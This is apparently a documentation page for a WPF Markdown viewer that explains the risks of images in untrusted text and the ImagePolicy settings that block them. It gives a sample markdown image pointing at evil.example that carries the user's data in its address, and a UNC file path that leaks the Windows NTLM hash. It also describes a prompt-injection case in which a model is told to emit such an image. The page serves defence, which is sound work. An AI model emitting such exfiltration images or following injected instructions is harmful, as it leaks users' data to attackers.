**English** | [Русский](Untrusted-Text-ru)

The viewer is often given text that nobody in your application wrote: a chat message, the answer of a
language model, a file from the internet. Such text cannot run code in the viewer, but its images can
send requests in its name.

## What images can do

The standard loader loads an image by its address as soon as the image is shown:

- **A leak of the Windows password hash.** `![](file://server/share/x.png)` or a UNC path makes Windows
  connect to that server and offer it the NTLM hash of the account. Such paths are blocked by default.
- **Data leaving with the address.** A model told by an injected instruction to show
  `![](https://evil.example/?q=…)` with your data in the address sends that data just by being shown.
- **Tracking.** The server of an image learns who opened the message and when.

## Turning loading down

`ImagePolicy` decides which images reach the loader; an image that does not pass shows its alt text.
The property is inherited: set it on a window or a list of messages.

| Policy | Loads |
|---|---|
| `MdImagePolicy.Default` | everything the loader can, except files on other computers |
| `MdImagePolicy.Offline` | own files, application resources and images inside the document — no network |
| `MdImagePolicy.Untrusted` | only application resources and images inside the document (`data:`) |

**`ChatView.xaml`**, a list of messages:

```xml
<ListBox ItemsSource="{Binding Messages}"
         mdv:MarkdownViewer.ImagePolicy="{x:Static mdv:MdImagePolicy.Untrusted}" />
```

A policy of your own lists the schemes and the hosts of the web it lets through.

**`MainWindow.xaml.cs`**, in the constructor after `InitializeComponent()` (`using Beresta.Markdown.Wpf;`):

```csharp
Viewer.ImagePolicy = new MdImagePolicy
{
    Schemes = ["https", "data"],
    Hosts = ["cdn.example.com"]
};
```

`AllowNetworkFiles = true` lets files on other computers through — for documents that really live on a
network share.

## What is safe already

- **Links** do not open by themselves: only on a click, and the standard opener opens only addresses of
  the web and mail — see [Application Links](Application-Links#your-own-link-opener).
- **Copying** puts on the clipboard the HTML of what is on the screen: an image the policy did not let
  through goes as its alt text — see [Copying](Copying).
- **HTML** does not run: known tags only format the text, the rest is shown as text — see
  [How It Renders](How-It-Renders#html-from-readmes). An `<img>` is an image like any other and obeys
  `ImagePolicy`. To show every tag as text, turn HTML off with `DisableHtml()` in `PipelineSetup` — see
  [Supported Markdown](Supported-Markdown#turning-elements-on-and-off).
- **Deep nesting** does not overflow the stack: quotes, lists and emphasis nested deeper than the limit
  are shown as their source text — see [How It Renders](How-It-Renders#nothing-disappears-silently).
